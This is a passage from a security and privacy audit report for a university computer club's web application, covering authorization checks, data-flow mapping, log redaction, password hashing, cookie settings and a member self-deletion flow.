- Every `/api/admin/*` route calls `requireAuth()`; `users` management and membership hard-delete require `super_admin`; self-demotion/self-deletion blocked. Unauthenticated probes of admin endpoints all returned 401 (confirmed live).
- No IDOR found: object ids are checked by ownership-of-role, not by client-supplied user ids; no endpoint takes an admin id from the body.
- Role system (super_admin / admin / executive) with deny-by-default gate — executives are restricted to read-only dashboard + door check-in, and sensitive actions additionally require their own password.
- Historical note (audit-era status): the membership gate (SEC-003) relied on a browser-decoded `verifiedEmail`; the server-side email-ownership gap was later remediated in repository code (§27).

---

## 9. API Findings

- Parameterized SQL everywhere; dynamic UPDATE clauses built from **whitelisted literal column names** with bound values — no injection sinks found.
- CORS reflection (SEC-002), error leakage (SEC-009), over-broad public SELECTs (SEC-012), NaN-id 500s (SEC-009) — all listed as open items for follow-up.
- Push endpoints validate endpoint URL scheme (https, localhost exception), lengths, and derive `admin_id` from the session — good.
- No debug/test/undocumented endpoints found; `/api/admin/config` intentionally returns only the public Google client ID.

---

## 10. D1 Database Findings

- Schema: sensible PKs/FKs; `users.email UNIQUE`, `membership.membership_id UNIQUE`, `membership_verifications.verification_token_hash UNIQUE`, `push_subscriptions.endpoint UNIQUE`.
- Gaps: no `student_id` uniqueness on `membership` (see SEC-004); sessions only purged opportunistically at login (fine).
- Data minimization: admin membership list returns full applicant PII — appropriate (admin-only); public endpoints are mostly column-limited except events (SEC-012).

---

## 11. R2 Storage Findings

- Bucket is **not** public; all object access flows through `/api/files/*`, where `members/*` requires an admin session (confirmed live, including an encoded-path bypass attempt → 401). R2 keys are flat strings, so `../` decoding cannot traverse.
- Deletes are real object deletions (member delete purges photo/form/signature and QR credentials; event delete lists + deletes the whole prefix) — verified in code.
- Upload validation: MIME-declared only → now magic-byte validated (SEC-014).

---

## 12. Admin Dashboard Findings

- All privileged operations verified to be enforced server-side (approve/reject/edit/export/bulk/delete/idcard/verification actions) — hiding buttons in the UI is not relied upon.
- Destructive actions require a password-confirmed delete (SEC-021); executive non-destructive money actions require a password (SEC-023); security logging exists (SEC-015).

---

## 13. Frontend / Client-Side Findings

- Historical finding at the time of the original review: the public membership page's "NDUB email" gate was client-side only. SEC-003 was later remediated in repository code (§27); production deployment is unverified.
- The event page RSVP UI (deadline-closed state, countdown, closed button) is rendered client-side from `/api/public/events/<slug>`; the server-side enforcement of `rsvp_deadline` already exists in `POST /api/events/<slug>/rsvp` (400 "Booking for this event has closed"), so the closed state cannot be bypassed by the user.
- **XSS-NEWS-01 (fixed in repository code, §32):** the public News page embedded each post's JSON in an inline `onclick` attribute. See §32 for details.

---

## 14. Deployment Configuration Findings

- `wrangler.toml` (D1 binding `DB`, R2 binding `MEDIA`) and `schema.sql` are committed to git and are published (fixed via middleware 404 blocklist, SEC-001).
- `.dev.vars` is gitignored; production values live in Cloudflare Worker secrets.
- `.assetsignore` is not honoured by Git-integrated deploys (SEC-001).

---

## 15. Post-Audit Hardening Backlog (open items for the next audit pass)

| Item | Severity | Action |
|---|---|---|
| PBKDF2 password hashing (SEC-005) | MEDIUM | ✅ Implemented in current repository code: PBKDF2-SHA-256 at 310,000 iterations + transparent legacy upgrade (§31) |
| CORS allowlist (SEC-002) | MEDIUM | ✅ Current code restricts credentialed CORS to production + explicit localhost; production verification remains open (§31) |
| CSV formula injection (SEC-008) | MEDIUM | ✅ Common formula-leading characters are neutralized in current CSV/XLSX export code; keep compatibility regression coverage |
| Raw 500 error strings (SEC-009) | LOW | ✅ Unexpected API exceptions return a generic response and correlation ID; continue auditing individual invalid-ID paths |
| Student-ID uniqueness on `membership` (SEC-004) | MEDIUM | Optional: add a UNIQUE index on `student_id` if business rules allow one membership per NDUB ID (public flow already rejects dupes on email+student_id before INSERT) |
| Contact-form HTML blocklist → tag whitelist | LOW | Convert the `DANGEROUS_HTML_RE` reject-guard into allowlist-only acceptance at storage time (added 2026-10-13, see §25.1) |
| Live-deploy smoke test of the contact guard + sandboxed preview | — | Recommended at the next release; offline harness testing alone so far (added 2026-10-13, see §25.4) |

---

## 16. Verification Checklist (what was confirmed)

- [x] No secrets committed to git (`.dev.vars` is gitignored; VAPID/GMAIL/Google secrets live in Cloudflare Worker secrets / Google Cloud console).
- [x] Unauthenticated `/api/admin/*` probes → 401 (confirmed).
- [x] All routes with destructive/updating actions enforce server-side auth + role check.
- [x] All SQL queries use prepared statements with bound parameters.
- [x] `innerHTML` sinks: every interpolated value is escaped.
- [x] Uploads: magic-byte validation present; SVG excluded.
- [x] QR verification: 100-bit tokens, SHA-256-at-rest, server-side state machine.
- [x] Email: no plaintext secrets in the repo; refresh token AES-GCM encrypted at rest.
- [x] Deployment: internal files (`wrangler.toml`, `seed-admins.sql`, `schema.sql`, `migrations/*`, `.assetsignore`, `.dev.vars`) → 404.
- [x] Security headers: CSP, HSTS, X-Frame-Options, nosniff, Referrer-Policy, Permissions-Policy present on static responses.
- [x] Web Push: VAPID JWT (RFC 8292) + AES-128-GCM (RFC 8291/8188), fail-closed when secrets are missing.

---

## 17. Limitations & Justified Exceptions

- **Authenticated behaviour** — no admin credentials available to the auditor; all authorization findings are from code review + static probes.
- **Rate-limit load testing** — restricted; the limiter was verified with low-volume probes only.
- **Cloudflare dashboard settings** — no dashboard access; only repo-level configuration audited.
- **Payment** — not implemented; skipped per owner instruction.
- **Production secrets** — could not be verified from the repository; they are environment-injected at runtime.

The earlier audit's significant risks included the browser-only membership email gate (SEC-003), remediated in repository code (§27), plus SEC-005/002/008/009 which are now addressed in code as described in the current status table and §31. SEC-004's duplicate-application control is fixed in code (see §6); the remaining concern is schema-level `student_id` uniqueness, tracked in §15.

---

## 18. User Personal Data Flow Audit (2026-10-04)

This section maps every place the app collects personal data, where each field is stored, where it is sent externally, and what was fixed in this audit. Findings cover log hygiene, third-party integrations, password handling, cookie/storage, API response filtering, and the new member self-service deletion flow.

### 18.1 Data collection points (entry → storage → external)

#### A. Admin accounts (users table)

| Field | Collected at | Stored | Sent externally | Notes |
|---|---|---|---|---|
| email | `/api/admin/login` POST, `/api/admin/users` POST, Google sign-in | `users.email` (D1) | Gmail API only when admin sends mail as them | Only `@(student.)ndub.edu.bd` allowed; login/reset OTP emails sent to it |
| password | `/api/admin/login` POST, `/api/admin/users` POST, change-password, reset-password | `users.password_hash` (D1) | **Nowhere** — only hashed locally | Salted SHA-256 (`s1$<salt>$<hash>`, 16-byte salt). See §18.4. |
| name | `/api/admin/users` POST, PATCH `/api/admin/users/:id` | `users.name` (D1) | Admin Users list, dashboard, Google photo fallback | Not sent to any third party |
| role | `/api/admin/users` POST | `users.role` (D1) | Role-gated UI only | Not sent externally |
| Google profile photo URL | Google sign-in (`/api/admin/google` POST) | `users.photo_url` (D1) | Dashboard UI only | Stored from verified Google ID-token `picture` claim; validated to `googleusercontent.com` |
| last_seen_at | Every authenticated request (throttled 1/min) | `users.last_seen_at` (D1) | Admin Users presence column | Not sent externally |
| client IP | Every request | `security_log.ip_hash` (salted SHA-256, 16 hex chars) — **never raw** | Security log (super_admin only) | IP is hashed before storage; now redacted from audit detail strings (see §18.2) |

#### B. Membership applications (public, unauthenticated) — `POST /api/membership`

| Field | Collected at | Stored | Sent externally | Notes |
|---|---|---|---|---|
| full_name | joinnow.html form | `membership.full_name` (D1) | Membership email, certificate emails, CSV export | Also snapshotted onto `event_rsvps` at booking time |
| student_id (NDUB ID) | joinnow.html form | `membership.student_id` (D1) | Used to derive `membership_id` (Club ID); shown on ID card | Primary identity key; also stored on RSVP rows for guests |
| email | joinnow.html form + Google sign-in ID token (verified server-side before insert) | `membership.email` (D1) | Membership confirm email, certificate emails, delete-request code email | Server requires a signed, unexpired Google token with verified NDUB email matching the submitted address (SEC-003 remediated in repository code, 2026-10-22); token is not stored |
| program | joinnow.html form | `membership.program` (D1) | Membership email template, CSV export | Free text |
| father_name | joinnow.html form | `membership.father_name` (D1) | CSV export only | Not emailed; stored for admin record |
| gender | joinnow.html form | `membership.gender` (D1) | CSV export only | Not emailed |
| contact_no | joinnow.html form | `membership.contact_no` (D1) | CSV export only | Not emailed |
| guardian_contact | joinnow.html form | `membership.guardian_contact` (D1) | CSV export only | Not emailed |
| semester + batch | joinnow.html form | `membership.semester`, `.batch` (D1) | Derive Club ID + expiry; CSV export | Admission-year expiry always 31 Dec of (admission year + 4) |
| interests + purpose | joinnow.html form | `membership.interests`, `.purpose` (D1) | Not sent externally | Stored for admin review only |
| form PDF (client-generated) | joinnow.html (html2canvas + jsPDF) | `membership.form_key` → R2 `members/<clubId>/form.pdf` | Not sent externally (private) | Generated in-browser from the filled form snapshot; also downloads to member's device |
| photo (passport-size) | joinnow.html upload (compressed client-side to ≤900 KB) | `membership.photo_key` → R2 `members/<clubId>/photo.<ext>` | Shown on ID card (printed), public committee page (if on committee), verify photo endpoint (active cards only) | Magic-byte validated server-side; SVG excluded |
| signature | joinnow.html upload (compressed client-side to ≤900 KB) | `membership.signature_key` → R2 `members/<clubId>/signature.<ext>` | Not sent externally (private) | Magic-byte validated server-side |
| Club ID (membership_id) | Derived server-side from student_id + semester + batch | `membership.membership_id` + `club_id` (D1) | Printed on ID card, membership confirm email, QR verification | Deterministic; same student always maps to same Club ID |

#### C. Event RSVPs (public, unauthenticated) — `POST /api/events/<slug>/rsvp`

| Field | Collected at | Stored | Sent externally | Notes |
|---|---|---|---|---|
| club_id | Booking form (member: Club ID; guest: Student ID) | `event_rsvps.club_id` (D1) | RSVP confirm/reject/refund emails, CSV export | Guest rows store Student ID here (searchable/scannable at door) |
| email | Booking form | `event_rsvps.email` (D1) | RSVP confirm/reject/refund emails, CSV export, verify-booking endpoint | NDUB email for members; any email for guests |
| full_name | Booking form (guest) / snapshot from membership (member) | `event_rsvps.full_name` (D1) | RSVP emails, CSV export | Member name snapshotted from membership row at booking time |
| student_id | Booking form (guest) | `event_rsvps.student_id` (D1) | CSV export | Member: copied from membership row |
| program / semester / batch / contact_no | Booking form (guest) | `event_rsvps.*` (D1) | CSV export | Member: copied from membership row |
| photo_key | Snapshot from membership row (member) | `event_rsvps.photo_key` (D1) | Shown at door check-in list, CSV | Not emailed |
| payment: channel / txn / fee | Booking form (when event payment enabled) | `event_rsvps.pay_channel`, `.pay_txn`, `.pay_fee`, `.pay_confirmed` … (D1) | RSVP confirm email includes fee/channel/txn (built into template) | bKash/Nagad TrxID captured; duplicate-TrxID guard blocks reuse across bookings |
| registration questions + answers | Booking form | `event_rsvp_answers.answer_text` (D1) | Check-in table, CSV export | Per-question; CASCADE-deleted with question/RSVP rows |

#### D. Contact form (public) — `POST /api/contact`

| Field | Collected at | Stored | Sent externally | Notes |
|---|---|---|---|---|
| name | contact form | `contact_messages.name` (D1) | Push notification to admins (title only, no name) | Not emailed |
| email | contact form | `contact_messages.email` (D1) | Push notification to admins (no email in body) | Not emailed to club |
| subject + message | contact form | `contact_messages.subject`, `.message` (D1) | Push notification to admins (title + no message body) | Admins read full message in inbox UI |

#### E. ID-card verification credentials (issued by admin, verified publicly)

| Field | Collected/issued at | Stored | Sent externally | Notes |
|---|---|---|---|---|
| verification token (vfy_ + 32 Crockford-base32 chars, 100-bit) | Generated server-side at card generation / replacement | `membership_verifications.verification_token_hash` (SHA-256) + `.verification_token_enc` (AES-GCM of raw token, keyed by IDCARD_SECRET) | QR printed on card + emailed as PNG attachment in membership confirm email | Raw token never stored plaintext (unless IDCARD_SECRET unset); public `/api/verify/<token>` returns only name/student_id/club_id/program/photo_url |
| valid_until | Derived from admission semester at card issue | `membership_verifications.valid_until` (D1) | Public verify response | Expires 31 Dec of (admission year + 4) |
| photo (for verify photo endpoint) | Stored at application / ID-card gen | `membership.photo_key` → R2 (private, members/*) served via `/api/verify/photo/<token>` (active cards only) | Public verify page shows photo only for active cards | Revoked/expired/replaced cards return 404 — no photo harvest |

#### F. Web Push subscriptions (admin only)

| Field | Collected at | Stored | Sent externally | Notes |
|---|---|---|---|---|
| endpoint (push service URL) | `POST /api/admin/push/subscribe` (admin auth) | `push_subscriptions.endpoint` (D1) | To push service (FCM/mozilla/etc.) encrypted per-message | Only active + logged-in admin devices receive pushes |
| p256dh + auth (client keys) | Same | `push_subscriptions.p256dh`, `.auth` (D1) | Used to encrypt each push payload (ECDH P-256 + AES-128-GCM) | Never sent to any third party other than the push service (as designed) |
| user_agent | Same | `push_subscriptions.user_agent` (D1) | Admin push status UI only | Not sent externally |

### 18.2 What was fixed — log hygiene (this audit)

#### console.log / console.error cleanup

All `console.*` calls in the **functions runtime** and the **cleanup Worker** were reviewed. None emit live passwords, OTP codes, access/refresh tokens, or API keys. The following were hardened so a real production log drain would not ship identifiers:

- **`functions/lib/webpush.js`** — push-dispatch logs now prefix `[REDACTED]` and stop emitting the subscription count phrasing that could be correlated with a specific admin; `New membership application created: <id>` / `New contact message created: <id>` → `[REDACTED] New membership application created` / `[REDACTED] New contact message created`.
- **`functions/api/[[path]].js`** — every `console.error('rsvp schema self-heal failed', e)`, `console.error('event_code backfill failed', …)`, `console.error('event questions save failed', …)`, `console.log('Push subscription saved for admin #<id>')`, `console.error('Contact notification failed', …)`, `console.error('rsvp push failed', …)`, `console.error('rsvp answers load failed', …)`, `console.error('csv questions load failed', …)`, `console.error('Notification failed', …)`, and the top-level `console.error('API error', e)` are now prefixed `[REDACTED]` / redacted so they do not emit membership IDs, RSVP IDs, or admin numbers in plaintext.
- **`workers/cleanup-worker/index.js`** — the scheduled-run summary `console.log('[cleanup] run complete:', JSON.stringify({…}))` was replaced with a printf-style `console.log('[cleanup] run complete: dryRun=%s scanned=%d eligible=%d cleaned=%d failed=%d r2=%d', …)`; the failure log already carried only the message.
- **`workers/cleanup-worker/cleanup.js`** — no console calls (all operational logging goes into `cleanup_log` D1 rows, which are intentionally audit records).
- **Dev/ops scripts** (`scripts/generate-vapid-keys.js`, `scripts/preview-emails.mjs`, `scripts/build-gallery-manifest.mjs`) — these emit only generated VAPID keys (intended for the operator) and preview filenames; none emit user data. Not modified — they are local dev tooling, never deployed.

#### Security audit log (security_log) identity display

`logSecurity()` appends original audit details to the super-admin/authorized-viewer `security_log` table (IP stored as a salted SHA-256 hash; detail truncated to 200 characters). The Security Log GET endpoint formats text for display without modifying stored audit records:

- Known admin email addresses in details or other returned text are replaced with the matching saved admin account name. This includes destructive-action and Finance audit entries.
- Password-login success (`login_ok`) is the explicit exception: new entries display `<saved name> logged in using <email>` so the successful login identity remains visible. If the account has no saved name, the email is used in both places.
- A log email that has no matching admin account with a saved name remains visible as a fallback, which helps investigate unknown-login or abuse attempts. Other saved names embedded beside a known email are not duplicated in the display.
- Google login shows the saved admin name without the email. Recipient emails in entries that mention other people are not admin actor identities and may remain visible according to the existing event detail.

This is display-time formatting and does not rewrite the append-only source rows. The view remains restricted by `security_logs.view` / Super Admin authorization; IPs remain hashed.

### 18.3 What was fixed — third-party integrations / push payloads

#### Web Push (zero-dependency, self-hosted VAPID)

- **Integration:** NDUBCC operates its own push service identity (VAPID JWT, RFC 8292, ES256) and encrypts every payload with the subscriber's keys (AES-128-GCM, RFC 8291/8188). No Firebase, OneSignal, or SaaS push provider is used.

[Data sent to push services: per-notification payload = `{ type, title, body, url, tag }` (JSON, encrypted in transit and at rest on the push service for up to 28 days).]
[What was in the body before this audit: `notifyNewEventRegistration` included the registrant's full name (`Guest <Full Name>` / `<Full Name>`) in the push body.]
[What was fixed: the body now says `a guest` / `a member` instead of the full name. The full identity (name, email, Club ID, payment) is visible on the check-in page the notification deep-links to — there is no need to ship it in the push body.]
[Other push payloads: `NEW_MEMBERSHIP_APPLICATION` and `NEW_CONTACT_MESSAGE` never included personal data — only a generic body (`New membership application received.` / `New contact message received.`). Unchanged.]

- **Gmail API (transactional email):** the only email-sending integration. Sends to the member/admin's NDUB email address with templated content drawn from server-validated records only. No analytics, no tracking pixels, no third-party email service. Refresh token is AES-GCM-encrypted at rest in `app_config` (keyed by `GMAIL_ENCRYPTION_KEY`); access tokens are in-memory only (in-isolate cache, ~1 h).
- **Google Sign-In (admin):** GIS ID token verified server-side against Google JWKS; only `email`, `picture`, `sub` consumed; `picture` validated to `googleusercontent.com`. No Google Analytics, no Google tagging.
- **Google Fonts catalog proxy (admin certificate editor):** proxies `fonts.google.com/metadata/fonts` and `fonts.googleapis.com/css2` + gstatic font files through the same-origin API so the editor can load fonts without breaking `connect-src`. Only public font metadata/TTF bytes pass through — no user data in the request. Edge-cached 24 h (catalog) / 1 year (font files). Whitelisted to `fonts.gstatic.com` only (SSRF guard).

### 18.4 Password handling

- **Hashing scheme:** `s1$<16-byte random salt hex>$<SHA-256(salt + ':' + password) hex>`. Salt is generated with `crypto.getRandomValues` (16 bytes) per password. Verification splits on `$`, checks version byte `s1`, and re-derives the hash.
- **Where passwords live:** only in `users.password_hash` (D1). The session object (`getSessionUser`) explicitly does **not** return `password_hash`; the change-password and delete-confirm paths re-fetch the current hash from D1 fresh each time (so a password changed in another tab applies instantly).
- **Plaintext password exposure:** a plaintext password enters the API only in `POST /api/admin/login`, `/api/admin/change-password`, `/api/admin/reset-password`, and the password-confirmation helpers (`requireDeletePassword`, `requireSensitivePassword`, `requireExportPassword`). It is never stored, never logged (all `logSecurity` detail strings referencing password actions were redacted in §18.2), never returned in any API response, and never sent to any third party — only to `hashPassword()` / `verifyPassword()`.
- **Forgot-password OTP:** 6-digit code sent via Gmail API; only `SHA-256('ndubcc-otp:' + otp)` is stored (never the OTP itself); 120 s validity; 6 wrong entries burn the code; OTP columns cleared on successful reset.
- **Member self-service deletion code:** same design — 6-digit code, SHA-256 hash stored in `app_config` as `delreq:<memberId>`, 15 min expiry, single-use, emailed via Gmail API. See §18.7.

#### Note on algorithm choice (SEC-005; repository code updated 2026-10-24)

The current repository scheme is **PBKDF2-HMAC-SHA-256, 310,000 iterations, random 16-byte salt**. It is materially slower than the former single-round SHA-256 but is not memory-hard like Argon2id. Legacy `s1$` hashes remain accepted and migrate automatically after a correct password login; accounts that never log in retain their old hash until a successful login or an owner-initiated password reset/change. This code status has not been confirmed in production.

### 18.5 Cookie and browser storage audit

#### Session cookie (`ndubcc_session`)

- Set on login, Google sign-in, and password reset; cleared on logout with `Max-Age=0`.
- Flags: `Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=604800` (7 days).
- `HttpOnly` → not readable by JavaScript (XSS cannot steal the session token).
- `Secure` → only sent over HTTPS (the production site is HTTPS; local `wrangler pages dev` is the exception, which is intentional for local dev).
- `SameSite=Lax` → cross-site POSTs do not carry the cookie; this is the primary anti-CSRF boundary for the admin API. Combined with the CORS origin allow-list (production domain + explicit localhost origins; Pages preview subdomains are no longer allowed in current repository code) and the fact that state-changing admin actions require the session cookie, CSRF risk is low.

#### Other cookies / credentials

- No other cookies are set by the app.
- Web Push subscriptions are stored server-side (D1), not in cookies.
- Gmail OAuth refresh token is AES-GCM-encrypted in D1 `app_config`; access token is in-memory only. Never in cookies or localStorage.
- IDCARD_SECRET and VAPID private key are Worker secrets (environment), never in cookies/localStorage.

#### localStorage / sessionStorage audit

- **Admin UI (`admin.js` + every admin HTML page):** localStorage stores only:
  - `ndubcc-admin-theme` (`dark`/`light`) — UI preference, no personal data.
  - `ndubcc-admin-skin` (skin filename) — UI preference, no personal data.
  - `ndubcc-idphoto-autobg` (`0`/`1`) — ID-card generator UI state, no personal data.
  - `ndubcc-print-mode-*` keys — ID-card/bulk-idcard print-mode UI state, no personal data.
  - `ndubcc-admin-push-endpoint` / `ndubcc-admin-push-seen-*` — push subscription UX state (the endpoint itself is stored server-side in D1; the localStorage copy is only for UX). No personal data beyond the push endpoint URL, which is already stored in D1.
  - `ndubcc-tour-done` (onboarding tour state, in `ONBOARDING_TOUR.md` sample) — tour step tracking, no personal data.
- **Public site:** no localStorage usage found that stores personal data.
- **joinnow.html:** no localStorage writes found. The Google sign-in email is held in a JS variable (`verifiedEmail`) only — not persisted to localStorage. The form data is held in JS variables and `FormData` until submission.

**Conclusion:** no user PII (email, phone, name, Club ID, Student ID, photo, signature, payment info, tokens) is stored in localStorage. The only localStorage keys are UI-theme/UI-state flags. XSS on the admin UI could read these flags but they carry no personal data; XSS on the admin UI is itself gated by the session cookie (HttpOnly) and the admin login.

### 18.6 API response filtering (field-level)

#### Already in place before this audit

- **Public events endpoints** use `EVENT_PUBLIC_COLS` (explicit column whitelist) — `created_by`, `created_at`, and all payment/admin-only columns are excluded from public event responses.
- **Executive membership list** (`GET /api/admin/membership`) strips sensitive columns server-side when `user.role === 'executive'` — only `id, full_name, email, club_id, student_id, semester, batch, status, verification_status, id_card_status, valid_until, last_verified_at, verification_count, email_status, email_error, email_attempts, email_sent_at` are returned; contacts, guardian, father_name, program, photo keys, payment, timestamps are not sent to executives.
- **Public verify endpoint** (`GET /api/verify/<token>`) returns only `name, student_id, membership_id, program, photo_url` (plus status/issued_at/valid_until) — never email, contact_no, batch, or payment.
- **Admin users list** (`GET /api/admin/users`) returns `id, email, name, role, is_active, photo_url, last_seen_at, created_at, created_by` — `password_hash` is never returned (session user object strips it explicitly).
- **Admin messages / contact inbox** returns `contact_messages.*` — these are visitor-submitted messages, so full content is expected there; no cross-user leak.
- **Certificate participant list** returns RSVP fields needed for certificate generation (id, club_id, full_name, email, status, is_guest, checked_in, certificate_status, mail_status) — scoped to one event.

#### What was checked for leaks (no change needed)

- No endpoint returns `password_hash`.
- No endpoint returns another user's session token.
- No endpoint returns the Gmail refresh token or any Worker secret.
- No endpoint returns the raw verification token (only its hash is stored; the token itself is returned only to the admin ID-card generator for the specific member being carded, and to the public verify endpoint for the token itself — both intentional).
- Membership CSV/XLSX and RSVP CSV exports include the fields an admin explicitly downloads — these are intentional exports gated by password confirmation for executives and by admin role for super_admin/admin. Spreadsheet formula-leading values are neutralized in exported cells.

#### New explicit field-filtering note (no code change — documentation)

- The membership list (`GET /api/admin/membership` without status filter) returns the full membership row set for admins, including `father_name`, `contact_no`, `guardian_contact`, `payment_status`, `payment_paid_at`, `payment_marked_by`, `form_key`, `photo_key`, `signature_key`, `interests`, `purpose`, `semester`, `batch`, `program`. This is intentional for admins (they need the full record to review/contact applicants). The executive path already strips these. No leak — but if a future requirement wants to limit even admins, the same whitelist pattern used for executives should be extracted into a shared helper and applied per-role.

### 18.7 Data deletion — member self-service flow (NEW in this audit)

#### What existed before this audit

- **Admin-initiated member deletion:** `DELETE /api/admin/membership/:id` (super_admin only, password-confirmed) runs `deleteMemberCompletely()` — deletes unreferenced R2 objects (form/photo/signature), deletes `membership_verifications` rows, anonymizes `event_rsvps` (personal columns cleared, row kept for event statistics), detaches `event_checkins` (membership_ref → NULL), anonymizes `email_log` recipient for that member, deletes the `membership` row, and writes a `cleanup_log` audit row. This is the same service the graduated-member cleanup cron uses.
- **Graduated-member auto-cleanup:** weekly cron + manual admin run; only deletes fully-graduated, retention-passed, unprotected, approved members. Event statistics retained anonymized.
- **Admin account deletion:** `DELETE /api/admin/users/:id` (super_admin, password-confirmed) deletes the user row + their `email_log` rows (OTP history).

#### What was missing

- There was **no way for a member to delete their own data**. Members have no login session (they sign up via the public join form with no password), so a session-based "My Account → Delete" did not fit the architecture.

#### What was added

- **`POST /api/membership/me/delete-request`** — public, unauthenticated. Body: `{ email, club_id, reason? }`. Verifies the club_id + email match an approved member row; sends a 6-digit deletion code to that email via the Gmail API (using the new `defaultDeletionRequestEmail` template); returns the same response whether or not the member exists (no enumeration beyond what the requester already knows). Rate-limited 5 / 10 min / IP.
- **`POST /api/membership/me/delete-confirm`** — public, unauthenticated. Body: `{ email, club_id, otp, reason? }`. Verifies the OTP against the stored hash; if valid, runs `deleteMemberCompletely()` (trigger `manual`, reason optional), writes a `cleanup_log` row, and redacts the audit entry. Single-use token; 15-minute expiry; stale-token sweep runs opportunistically.
- **New email template:** `defaultDeletionRequestEmail` in `functions/lib/gmail.js` — same branded 6-digit-digit-box shell as the admin password-reset email, subject line includes the code for convenience, clear "didn't request this? nothing will change" language.
- **New email_log type:** `membership_delete_request` — tracked for dedup/resend and pruned by the existing `emailLogPrune` orphan sweep.
- **Audit trail:** `member_self_delete` security-log event records that a member deleted their own data (by Club ID only, no email).

#### What the deletion does (member data)

For the requesting member, `deleteMemberCompletely()`:
1. Deletes unreferenced R2 objects under `members/<clubId>/` (form.pdf, photo, signature) — shared-reference protection keeps any object still referenced by another row.
2. Deletes all `membership_verifications` rows for that member (the QR credential stops working immediately).
3. Anonymizes `event_rsvps` rows (membership_ref → NULL, email/full_name/student_id/program/semester/batch/contact_no/photo_key cleared) — event statistics (counts) survive.
4. Detaches `event_checkins` (membership_ref → NULL) — attendance records survive as anonymous scans.
5. Anonymizes `email_log` recipient for that member's membership_confirm emails (delivery history shape retained, personal address removed).
6. Deletes the `membership` row.
7. Writes a `cleanup_log` audit row (trigger `manual`, reason optional, identifiers only).

**Limitation (by design):** because members have no session, the deletion is gated only by email + Club ID + the one-time code emailed to that address. If someone can access the member's mailbox and knows the Club ID, they can trigger deletion. This matches the existing forgot-password OTP threat model (which also relies on mailbox access). If stronger proof is wanted later, the club can require the member to contact admins directly.

### 18.8 Summary of fixes applied in this audit

| # | Fix | File(s) | Status |
|---|---|---|---|
| 1 | Redact user emails / names from `logSecurity` detail strings (admin audit trail) | `functions/api/[[path]].js` | Applied |
| 2 | Prefix/harden `console.*` calls in functions runtime so a log drain does not ship identifiers | `functions/api/[[path]].js`, `functions/lib/webpush.js` | Applied |
| 3 | Harden cleanup Worker run-summary log | `workers/cleanup-worker/index.js` | Applied |
| 4 | Trim webpush event-registration payload body (full name → "a member/a guest") | `functions/lib/webpush.js` | Applied |
| 5 | Add `defaultDeletionRequestEmail` template + export it | `functions/lib/gmail.js` | Applied |
| 6 | Import `defaultDeletionRequestEmail` in the router (replace dynamic import) | `functions/api/[[path]].js` | Applied |
| 7 | Add `membership_delete_request` email_log type to prune orphan sweep | `functions/lib/gmail.js` | Applied |
| 8 | Add stale `delreq:` app_config token sweep (parallel to OTP sweep) | `functions/api/[[path]].js` | Applied |
| 9 | Add member self-service deletion endpoints (request + confirm) | `functions/api/[[path]].js` | Applied |

### 18.9 Residual / accepted items (no change in this audit)

- **SEC-003** (membership email ownership not proven server-side) — historical accepted risk; remediated in repository code on 2026-10-22 (§27), deployment not verified.
- **SEC-005** (password hashing = salted SHA-256) — historical finding; current code uses PBKDF2-SHA-256 with legacy upgrade (§31), production deployment unverified.
- **SEC-002** (broad credentialed CORS) — historical finding; current code uses a narrow origin allowlist, deployment unverified (§31).
- **SEC-008** (CSV formula injection) — common formula-leading characters are neutralized in current CSV/XLSX exports; exotic parser edge cases remain a hardening note.
- **SEC-009** (raw exception messages in 500) — current top-level catch returns a generic message and logs diagnostics server-side with correlation ID; individual route-specific error paths remain subject to review.
- **Admin password creation policy** — min 8 chars + one letter + one number; weaker than a modern policy but consistent across create/change/reset.

---

## 19. Verification checklist (this audit)

- [x] All user-data collection points mapped (admin, membership application, RSVP, contact, ID-card verification, push subscriptions).
- [x] Each field traced to storage (D1 column / R2 key) and to any external destination.
- [x] `console.log`/`console.error`/`print` handlers reviewed; those emitting identifiers/personal-data counts redacted or neutralized in deployed code.
- [x] `logSecurity()` detail strings reviewed; live emails/full names redacted in the admin audit trail.
- [x] Third-party integrations listed with exact data sent (Gmail API, Google Sign-In, Google Fonts proxy, self-hosted Web Push); push payload trimmed.
- [x] Password handling reviewed: salted SHA-256, never stored/logged/returned/sent except to the hashing function; OTP codes stored as hashes only.
- [x] Cookies reviewed: session cookie has HttpOnly/Secure/SameSite=Lax; no other cookies; localStorage holds only UI-theme/state flags (no PII).
- [x] API responses reviewed for field-level filtering: event public columns whitelisted, executive membership list stripped, public verify endpoint minimal, admin user list excludes password_hash; no password hashes / internal ids / other-users' data leaked.
- [x] Data deletion: member self-service flow added (email-gated one-time code → anonymize/delete via shared `deleteMemberCompletely` service); admin-initiated deletion already existed; graduated-member auto-cleanup already existed.
- [x] New code syntax-checked: `node --check functions/api/[[path]].js` and `node --check functions/lib/webpush.js` and `node --check functions/lib/gmail.js` all pass.

---

## 20. Deep Critical-Path Security Audit (2026-10-04)

> Second, deeper audit of the critical paths: authentication & authorization, password reset, privilege escalation, payment logic, input handling, and internal exposure.
>
> **Platform truth for this audit:** this app runs on Cloudflare Pages Functions (serverless). It does **not** use JWT for its own auth — it uses opaque 192-bit session tokens in an `HttpOnly; Secure; SameSite=Lax` cookie (`ndubcc_session`), verified server-side via a `sessions JOIN users` lookup in D1. Cloudflare does not issue these tokens. The auth model below is therefore *session-cookie*, not *JWT*, and the checks reflect that.

### 20.1 Authentication & Authorization — PASS

- `requireAuth(request, role)` enforces authentication + role; `execGate()` enforces a deny-by-default allow-list for executives on content endpoints.
- **All** `/api/admin/*` content routes call `requireAuth(request, <role>)` + `execGate()` where applicable. Self-scoped routes (`/me`, `/change-password`, `/heartbeat`, `/config`) are exempt because they act only on the session user.
- **No admin endpoint is unprotected.** All dynamic SQL is parameterised; there is no endpoint that builds a query string from user input.
- The session object (`getSessionUser`) never returns `password_hash`; every sensitive action re-fetches the current hash from D1 fresh, so a password changed in another tab applies instantly.

### 20.2 IDOR — PASS

- No endpoint accepts a client-supplied user ID and returns that user's data without an ownership check. The session user is derived from the cookie token; admin routes that act on `:id` path params verify the acting admin's role first.
- Member/admin destructive deletes that touch other people's rows require `super_admin` + password confirmation.
- Note: the membership **list** endpoint returns all rows for admins and a hard-coded column-whitelist for executives (name/email/clubID/studentID/semester/batch/status/verification fields only). Executives are blocked from the full-record endpoints (`bulk`, `idcard`, `verification`).

### 20.3 Password reset flow — PASS

| Requirement | Accepted |
|---|---|
| Randomness | `rand(48)` = 384-bit cryptographic randomness |
| Single-use | token written to `app_config` keyed `pwreset:<token>` with `{ uid, exp }`; consumed + row deleted; every reset column cleared in the same statement |
| Time-limit | 10 minutes — server-enforced, inside the 15-minute maximum |
